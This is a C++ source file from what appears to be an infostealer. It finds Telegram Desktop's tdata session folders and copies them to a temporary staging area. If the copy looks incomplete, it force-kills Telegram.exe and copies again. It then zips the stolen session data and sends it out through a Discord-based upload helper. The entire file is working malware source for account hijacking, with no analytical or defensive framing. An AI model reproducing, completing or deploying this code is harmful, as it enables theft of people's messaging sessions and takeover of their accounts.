#include "telegram_stealer.h"
#include "discord.h"
#include "utils.h"
#include <windows.h>
#include <shlobj.h>
#include <tlhelp32.h>
#include <filesystem>
#include <string>
#include <vector>
#include <sstream>

namespace fs = std::filesystem;

namespace telegram_stealer {

static bool kill_by_name(const char* name) {
    bool killed = false;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return false;
    PROCESSENTRY32 pe; pe.dwSize = sizeof(pe);
    if (Process32First(snap, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, name) == 0) {
                HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                if (h) { TerminateProcess(h, 0); WaitForSingleObject(h, 5000);
                          CloseHandle(h); killed = true; }
            }
        } while (Process32Next(snap, &pe));
    }
    CloseHandle(snap);
    if (killed) Sleep(1000);
    return killed;
}

bool steal_telegram() {
    utils::print_debug("[*] Telegram: Starting harvest...");

    std::vector<std::string> search_paths;
    char path[MAX_PATH];
    if (SHGetSpecialFolderPathA(NULL, path, CSIDL_APPDATA, FALSE))
        search_paths.push_back(std::string(path) + "\\Telegram Desktop\\tdata");
    if (SHGetSpecialFolderPathA(NULL, path, CSIDL_LOCAL_APPDATA, FALSE))
        search_paths.push_back(std::string(path) + "\\Telegram Desktop\\tdata");

    std::string tmp = utils::create_temp_directory();
    if (tmp.empty()) return false;

    std::string final_stage = tmp + "\\tdata_combined";
    fs::create_directories(final_stage);

    int paths_found = 0;
    for (const auto& tdata : search_paths) {
        if (!utils::dir_exists(tdata)) continue;
        paths_found++;
        utils::print_debug("[*] Telegram: Found source at " + tdata);

        // Pass 1: Robocopy
        utils::copy_folder_robust(tdata, final_stage);
    }

    if (paths_found == 0) {
        utils::print_debug("[!] Telegram: No installations found.");
        return false;
    }

    unsigned long long size = utils::get_directory_size(final_stage);
    utils::print_debug("[*] Telegram: Total Staging size = " + std::to_string(size / 1024) + " KB");

    // Pass 2: If size seems too small for a real installation, kill and retry with lock bypass
    if (size < 5120) { // < 5MB is highly suspicious for tdata
        utils::print_debug("[!] Telegram: Data seems incomplete. Forcing kill-and-retry...");
        kill_by_name("Telegram.exe");
        for (const auto& tdata : search_paths) {
            if (utils::dir_exists(tdata)) utils::copy_folder_robust(tdata, final_stage);
        }
        size = utils::get_directory_size(final_stage);
        utils::print_debug("[*] Telegram: Post-kill Staging size = " + std::to_string(size / 1024) + " KB");
    }

    if (size == 0) return false;

    std::string zipfile = tmp + "\\Telegram_Session.zip";
    utils::print_debug("[*] Telegram: Zipping combined staging...");
    if (!utils::zip_folder(final_stage, zipfile)) {
        utils::print_debug("[!] Telegram: Final zip failed.");
        return false;
    }

    size_t zip_kb = 0;
    try { zip_kb = fs::file_size(zipfile) / 1024; } catch (...) {}
    utils::print_debug("[*] Telegram: Final Zip size = " + std::to_string(zip_kb) + " KB");

    return discord::send_file(zipfile, "Telegram_Session");
}

} // namespace telegram_stealer
